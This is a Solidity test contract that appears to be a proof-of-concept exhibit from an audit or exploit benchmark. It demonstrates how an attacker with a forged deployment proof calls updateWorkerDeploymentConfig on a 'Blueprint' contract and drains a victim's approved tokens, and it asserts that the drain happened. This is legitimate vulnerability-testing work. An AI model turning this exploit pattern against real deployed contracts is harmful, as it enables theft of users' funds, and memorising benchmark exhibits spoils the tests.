// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_9016_L03_r1 is ExhibitHarness {
    address constant VICTIM = address(0xBEEF);
    address constant ATTACKER = address(0xCAFE);
    bytes32 projectId;
    bytes32 requestID;

    function exploit() internal override {
        _impact("token_decimals", 18);
        _victim(VICTIM);
        _attacker(ATTACKER);
        _protocol(address(blueprint));

        _setup();

        vm.startPrank(VICTIM);
        mockToken.approve(address(blueprint), type(uint256).max);
        (projectId, requestID) = _createAgent();
        vm.stopPrank();

        vm.startPrank(ATTACKER);
        blueprint.submitDeploymentRequest(projectId, requestID);
        blueprint.submitProofOfDeployment(projectId, requestID, "forged-proof");
        vm.stopPrank();

        uint256 victimBefore = mockToken.balanceOf(VICTIM);
        vm.prank(ATTACKER);
        try blueprint.updateWorkerDeploymentConfig(address(mockToken), projectId, requestID, "newconfig") {
        } catch {}
        uint256 victimAfter = mockToken.balanceOf(VICTIM);
        assertLt(victimAfter, victimBefore, "victim not drained");
    }

    function _setup() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 50e18);
        mockToken.mint(VICTIM, 1000e18);
    }

    function _createAgent() private returns (bytes32 pid, bytes32 rid) {
        pid = bytes32(uint256(1));
        rid = blueprint.createAgentWithToken(
            pid,
            "base64Proposal",
            address(0),
            "serverURL",
            address(mockToken)
        );
    }
}
